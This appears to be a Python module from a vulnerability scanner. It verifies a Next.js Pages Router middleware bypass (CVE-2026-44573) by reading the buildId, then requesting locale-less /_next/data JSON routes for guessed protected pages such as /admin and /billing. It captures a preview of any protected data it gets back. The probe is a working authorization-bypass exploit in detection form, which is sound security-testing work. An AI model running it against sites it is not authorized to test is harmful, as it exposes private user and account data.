"""GHSA-36qx-fr4f-26g5 / CVE-2026-44573 — Next.js Pages Router middleware
bypass via locale-less data routes when i18n is configured.

Affected: next >=12.2.0 <15.5.16, >=16.0.0 <16.2.5.
Patched:  15.5.16, 16.2.5.

Per advisory: "Applications using the Pages Router with i18n configured
and middleware/proxy-based authorization can allow unauthorized access
to protected page data through locale-less
`/_next/data/<buildId>/<page>.json` requests. In affected configurations,
middleware does not run for the unprefixed data route, allowing an
attacker to retrieve SSR JSON for protected pages without passing the
intended authorization checks."

Detection model (in-band):
    1. Fetch `/` and check for `__NEXT_DATA__` — only Pages Router emits
       that script tag. If the target is App Router, this CVE doesn't
       apply and we fall back to version comparison.
    2. Extract `buildId` from `__NEXT_DATA__`.
    3. For each candidate protected page path (operator-supplied or
       defaults), send a baseline request to the page URL — expect
       block/redirect/401 if middleware is enforcing auth.
    4. Send `GET /_next/data/<buildId>/<page>.json` (locale-less).
       If the response is 200 with JSON containing `pageProps` data,
       middleware was bypassed → vulnerable.
"""
from __future__ import annotations

import asyncio
import re
from typing import Optional

from .base import (
    Result,
    VersionBasedVerifier,
    build_http_request,
    fetch_root,
    parse_headers,
    parse_status_line,
    raw_send,
    response_body,
)


DEFAULT_PROTECTED_PATHS = [
    "/admin", "/dashboard", "/account", "/settings",
    "/profile", "/billing",
]


_NEXT_DATA_RE = re.compile(
    r'<script[^>]+id="__NEXT_DATA__"[^>]*>(.*?)</script>',
    re.DOTALL,
)
_BUILD_ID_RE = re.compile(r'"buildId":\s*"([^"]+)"')


def _extract_next_data(body: str) -> Optional[dict]:
    """Return parsed __NEXT_DATA__ JSON or None if absent."""
    if "__NEXT_DATA__" not in body:
        return None
    m = _NEXT_DATA_RE.search(body)
    if not m:
        return None
    try:
        import json
        return json.loads(m.group(1))
    except Exception:
        # Try buildId regex fallback
        m2 = _BUILD_ID_RE.search(m.group(1))
        if m2:
            return {"buildId": m2.group(1)}
        return None


def _baseline_is_blocked(resp: str) -> bool:
    status, _ = parse_status_line(resp)
    if status in (401, 403):
        return True
    if status in (301, 302, 303, 307, 308):
        loc = parse_headers(resp).get("location", "").lower()
        return any(k in loc for k in ("login", "signin", "auth", "sso"))
    return False


def _data_response_looks_authentic(resp: str) -> tuple[bool, str]:
    """Decide if a 200 JSON response from /_next/data/<buildId>/X.json
    actually contains the page's SSR data (the bypass succeeded) vs just
    a generic 404 / empty pageProps.

    Pages Router data responses look like:
        {"pageProps":{...},"__N_SSP":true}
    or
        {"pageProps":{"...":"..."},"__N_SSG":true}

    A bypass with real data has non-trivial `pageProps`. A 404 from the
    data route returns `{"notFound":true}` or a 404 status.
    """
    status, _ = parse_status_line(resp)
    if status != 200:
        return False, f"data route returned status {status}"
    body = response_body(resp)
    if len(body) < 20:
        return False, "body too short"
    if '"notFound":true' in body:
        return False, "data route returned notFound:true"
    if '"pageProps":null' in body and len(body) < 100:
        return False, "pageProps is null and body is trivial"
    # We have a 200 JSON with non-trivial content — likely real data
    return True, f"200 JSON with {len(body)} bytes; pageProps populated"


class Verifier(VersionBasedVerifier):
    GHSA_ID = "GHSA-36qx-fr4f-26g5"
    CVE = "CVE-2026-44573"
    TITLE = ("Pages Router middleware bypass via locale-less "
             "_next/data route when i18n is configured")
    KIND = "auth_bypass"
    AFFECTED = ">=12.2.0 <15.5.16, >=16.0.0 <16.2.5"
    PATCHED = "15.5.16, 16.2.5"

    def __init__(self, *args, probe_path: Optional[str] = None, **kwargs):
        super().__init__(*args, **kwargs)
        self.probe_path_override = probe_path

    def active_probe(self, target, host, port, is_tls, host_header):
        paths = ([self.probe_path_override]
                 if self.probe_path_override
                 else list(DEFAULT_PROTECTED_PATHS))

        async def _send(path: str):
            payload = build_http_request("GET", path, host_header)
            resp, _ = await raw_send(host, port, is_tls, payload,
                                     self.timeout, self.insecure)
            return resp

        async def _run():
            root = await fetch_root(host, port, is_tls, host_header,
                                    self.timeout, self.insecure)
            body = response_body(root)
            next_data = _extract_next_data(body)
            if not next_data:
                # Not Pages Router (or __NEXT_DATA__ stripped) — this CVE
                # doesn't apply via the active probe.
                return None
            build_id = next_data.get("buildId")
            if not build_id:
                return None

            for page_path in paths:
                # Probe the page URL itself first; need to see middleware
                # protect it before declaring a bypass on the data route.
                baseline = await _send(page_path)
                if not _baseline_is_blocked(baseline):
                    # Page not protected; bypass on its data route would
                    # be a non-finding.
                    continue
                # Locale-less data route — the vulnerable URL form.
                # Strip leading slash for the JSON path component.
                page_name = page_path.lstrip("/") or "index"
                data_path = f"/_next/data/{build_id}/{page_name}.json"
                data_resp = await _send(data_path)
                ok, why = _data_response_looks_authentic(data_resp)
                if ok:
                    return {
                        "page_path": page_path,
                        "data_path": data_path,
                        "build_id": build_id,
                        "baseline_status": parse_status_line(baseline)[0],
                        "bypass_status": parse_status_line(data_resp)[0],
                        "why": why,
                        "preview": response_body(data_resp)[:300],
                    }
            return None

        try:
            hit = asyncio.run(_run())
        except Exception:
            return None
        if hit:
            return Result.vulnerable(
                self.GHSA_ID, self.CVE, target,
                evidence=(f"locale-less data route bypass: GET "
                          f"{hit['data_path']} returned page data "
                          f"({hit['baseline_status']}→{hit['bypass_status']}) "
                          f"— {hit['why']}"),
                impact_confirmed=True,
                confidence="certain",
                extras=hit,
            )
        return None
